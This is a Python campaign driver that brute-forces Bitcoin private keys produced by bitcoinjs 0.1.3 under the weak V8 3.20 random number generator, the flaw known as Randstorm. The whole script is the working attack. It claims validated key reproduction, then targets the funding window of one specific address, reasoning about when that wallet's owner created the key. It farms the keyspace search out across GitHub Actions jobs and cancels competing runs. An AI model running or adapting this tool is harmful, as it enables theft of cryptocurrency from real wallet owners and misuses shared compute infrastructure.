"""Randstorm (V8 3.20 + bitcoinjs 0.1.3) campaign driver, v2.

Model validated end-to-end on 2026-12-12 against Node 0.11.6 (V8 3.20.14)
running the real bitcoinjs-0.1.3-min.js:  the private key is exactly
reproduced from (p, d0, d1, sr=2), where
    p  = process start ms (srand seed, low 32 bits)
    d0 = T0 - p     (pool build  - process start)
    d1 = T1 - T0    (first getByte - pool build)
    sr = rand() draws consumed before the context MWC seed (2 = Windows)

Each stage sweeps p over [base, base+span) and d0/d1 over the given
inclusive ranges, in batches small enough for one 6 h CI job.

Usage:  python rs_drive2.py [TAG ...]
"""
import json
import os
import sys
import time

import rs_campaign as rc

STATE = r"C:\opt\crypto\hunt\win\rs_drive2_state.json"
C0_RUNS = r"C:\opt\crypto\hunt\win\c0_runs.json"

MAXKEYS = 1900000000          # keys per chunk that fit in the 355 min job
NCHUNK = 20

TX = 1395042082000             # funding tx of 1NUhcfv (block 290976)
# Withdrawal pipeline: 1MdQN99 funded 1395037220 -> 16gY6q 1395038931 ->
# 1NUhcfv 1395042082.  A user who generated a fresh web wallet and then
# withdrew would have created the key shortly *before* the pipeline started,
# so the 90 min ending at the payout is the highest-probability window.
WBASE = TX - 5400000
WSPAN = 5400000

# Validated by jsbn_test.js (node 0.11.6): p=1797075869888, d0=78,
# d1=1624, sr=2  ->  360d6e7d...346  ->  17znN2JEXoGeCucMKNBkXbzhkqSfi5eEru
# jsbn1.txt: T0=1797075869966 T1=1797075871512 (gap 1546), PRIV 32950299...,
# ADDR 1Nyoh6t7Vsu1G3jtRNzcLRNLjoJniNSq8U (hash160 f118e94d...).
# validate2.py: p=1797075869888, sr=2, d0=78, T1-p=1624 => gap=1546.
SELFTEST = dict(tag="Z0", base=1797075869888, span=1, d0min=78, d0max=78,
                d1min=1546, d1max=1546, sr=2, sm=0,
                target="f118e94d9963a5dd2cc4ff65d2f293e93df86af0")
# Multi-key selftest (jsbn_multi.js, node 0.11.6 + real bitcoinjs 0.1.3):
# one session, 4 ECKey() calls -> 4 consecutive RC4 segments.  p=1797080359096,
# T0=1797080360285 (d0=1189), T1=1797080360300 (d1=15).  Key #2 (offset 33)
# is 19xv6M1x4SifxyTkFM12m9jYsZ9rWPGp6Z / h160 62543409...
SELFTEST2 = dict(tag="Z1", base=1797080359096, span=1, d0min=1189, d0max=1189,
                 d1min=15, d1max=15, sr=2, sm=0, off=33,
                 target="62543409778b61ce836d13e5f5f5f84e5796d3bb")

# Ordered by probability density.  d0 = renderer start -> bitcoinjs eval
# (page load, ~50-1000 ms); d1 = eval -> first getByte (auto-generate = ms,
# click = seconds).  sr = rand() draws before the context MWC seed (2 on
# Windows V8 3.20; 1/3 are cheap alternates).
# Short window right before the withdrawal pipeline started (1MdQN99 funded
# 1395037220).  Used for the cheap multi-key-offset hedges.
HBASE = TX - 1800000
HSPAN = 1800000

STAGES = [
    # One-key CI check of the whole pipeline (known key from node 0.11.6).
    SELFTEST,
    # Second CI check: 4-key session, offset 33 (multi-key RC4 stream).
    SELFTEST2,
    # Core bet: auto-generating page, d1 <= 48 ms, 90 min ending at payout.
    dict(tag="A", base=WBASE, span=WSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=2, sm=0, off=0),
    # Multi-key hedges: the displayed address was key #2/#3/#4 of the session
    # (offsets 33/66/99), over the 30 min before the withdrawal pipeline.
    dict(tag="H1", base=HBASE, span=HSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=2, sm=0, off=33),
    dict(tag="H2", base=HBASE, span=HSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=2, sm=0, off=66),
    dict(tag="H3", base=HBASE, span=HSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=2, sm=0, off=99),
    # Same window, wider click delay (up to 200 ms).
    dict(tag="B", base=WBASE, span=WSPAN, d0min=0, d0max=1000, d1min=49, d1max=200, sr=2, sm=0, off=0),
    # skiprand alternates for the cheap core region.
    dict(tag="C", base=WBASE, span=WSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=1, sm=0, off=0),
    dict(tag="D", base=WBASE, span=WSPAN, d0min=0, d0max=1000, d1min=0, d1max=48, sr=3, sm=0, off=0),
    # Slow page load (up to 3 s) with the core d1.
    dict(tag="E", base=WBASE, span=WSPAN, d0min=1001, d0max=3000, d1min=0, d1max=48, sr=2, sm=0, off=0),
    # Long click delay (0.2-0.6 s) for the core window.
    dict(tag="F", base=WBASE, span=WSPAN, d0min=0, d0max=1000, d1min=201, d1max=600, sr=2, sm=0, off=0),
]


def load_state():
    if os.path.exists(STATE):
        try:
            return json.load(open(STATE))
        except Exception:
            pass
    return {"done": [], "c0": False}


def save_state(st):
    json.dump(st, open(STATE, "w"))


def api_json(path):
    st, d = rc.api(path)
    return d if st != "ERR" else {}


def run_status(rid):
    d = api_json("/actions/runs/%d" % rid)
    return d.get("status"), d.get("conclusion")


def dispatch(start, count, stage):
    body = {"ref": "main", "inputs": {
        "mode": "rsjs", "start": str(start), "count": str(count),
        "eb": "32", "pfx": "", "rbase": str(stage["base"]),
        "rtarget": stage.get("target", ""),
        "rd0max": str(stage["d0max"]), "rd1max": str(stage["d1max"]),
        "rd0min": str(stage.get("d0min", 0)), "rd1min": str(stage.get("d1min", 0)),
        "rt1rel": "1",
        "rskiprand": str(stage["sr"]), "rskipmath": str(stage["sm"]),
        "rsoff": str(stage.get("off", 0)),
        "rwin": str(stage.get("win", 1))}}
    return rc.api("/actions/workflows/scan.yml/dispatches", "POST", body)


def wait_ids(ids, tag):
    while True:
        pend = [i for i in ids if (run_status(i) or ("", ""))[0] != "completed"]
        rc.log("%s: waiting %d/%d" % (tag, len(pend), len(ids)))
        if not pend:
            return
        time.sleep(60)


def collect_c0(st):
    if st.get("c0"):
        return
    if not os.path.exists(C0_RUNS):
        st["c0"] = True
        return
    ids = json.load(open(C0_RUNS))
    wait_ids(ids, "C0")
    n = 0
    for rid in ids:
        n += rc.collect(rid, "C0")
    rc.log("C0 collected hits=%d" % n)
    st["c0"] = True
    save_state(st)


def run_batch(stage, base, span):
    tag = "%s@%d" % (stage["tag"], stage["base"] + base)
    nch = max(1, min(NCHUNK, span))
    per = span // nch
    nkeys = (stage["d0max"] - stage.get("d0min", 0) + 1) * \
            (stage["d1max"] - stage.get("d1min", 0) + 1)
    keys = per * nkeys
    rc.log("batch %s span=%d d0=%d..%d d1=%d..%d sr=%d keys/chunk=%.3g est=%.1f h"
           % (tag, span, stage.get("d0min", 0), stage["d0max"],
              stage.get("d1min", 0), stage["d1max"], stage["sr"], keys,
              keys / 125000.0 / 3600))
    if keys > MAXKEYS:
        rc.log("batch %s TOO BIG" % tag)
        return False

    rc.cancel_others()
    rc.wait_slots_free()

    starts = []
    for i in range(nch):
        s0 = i * per
        cnt = per if i < nch - 1 else (span - (nch - 1) * per)
        starts.append((base + s0, cnt))

    before = {r["id"] for r in rc.runs("queued") + rc.runs("in_progress") + rc.runs("completed")}
    sent = 0
    for (s0, cnt) in starts:
        for attempt in range(4):
            stt, d = dispatch(s0, cnt, stage)
            if stt != "ERR":
                sent += 1
                break
            rc.log("batch %s dispatch err start=%d attempt=%d: %s" % (tag, s0, attempt, d))
            time.sleep(5 + 5 * attempt)
        time.sleep(1.2)
    rc.log("batch %s dispatched %d/%d" % (tag, sent, nch))
    if sent == 0:
        rc.log("batch %s dispatched nothing; retrying later" % tag)
        return False

    deadline = time.time() + 6.6 * 3600
    t_start = time.time()
    mine = set()
    while time.time() < deadline:
        time.sleep(60)
        rc.cancel_others()
        cur = {r["id"]: r for r in rc.runs("queued") + rc.runs("in_progress") + rc.runs("completed")}
        for rid, r in cur.items():
            if rid not in before and r["name"].startswith("rsjs"):
                mine.add(rid)
        pend = [rid for rid in mine if cur.get(rid, {}).get("status") != "completed"]
        rc.log("batch %s: runs=%d pending=%d" % (tag, len(mine), len(pend)))
        if mine and not pend:
            break
        if not mine and time.time() - t_start > 900:
            rc.log("batch %s: no runs appeared after 15 min" % tag)
            return False

    hits = 0
    # Let GitHub finalise the last logs before downloading them (a hit printed
    # in the final seconds would otherwise be missed).
    time.sleep(25)
    for rid in sorted(mine):
        hits += rc.collect(rid, tag)
    rc.log("batch %s done hits=%d" % (tag, hits))
    return bool(mine)


def main():
    only = sys.argv[1:] or None
    st = load_state()
    collect_c0(st)

    for stage in STAGES:
        if only and stage["tag"] not in only:
            continue
        if stage.get("target"):
            stage = dict(stage, target=stage["target"])
        nkeys = (stage["d0max"] - stage.get("d0min", 0) + 1) * \
                (stage["d1max"] - stage.get("d1min", 0) + 1)
        per = max(1, MAXKEYS // max(1, nkeys))
        batch_span = per * NCHUNK
        off = 0
        while off < stage["span"]:
            span = min(batch_span, stage["span"] - off)
            key = "%s@%d" % (stage["tag"], stage["base"] + off)
            if key in st["done"]:
                off += span
                continue
            ok = False
            for attempt in range(3):
                ok = run_batch(stage, off, span)
                if ok:
                    break
                rc.log("stage %s off=%d attempt %d failed; retry in 5 min"
                       % (stage["tag"], off, attempt))
                time.sleep(300)
            if not ok:
                break
            st["done"].append(key)
            save_state(st)
            off += span
    rc.log("rs_drive2 finished")


if __name__ == "__main__":
    main()
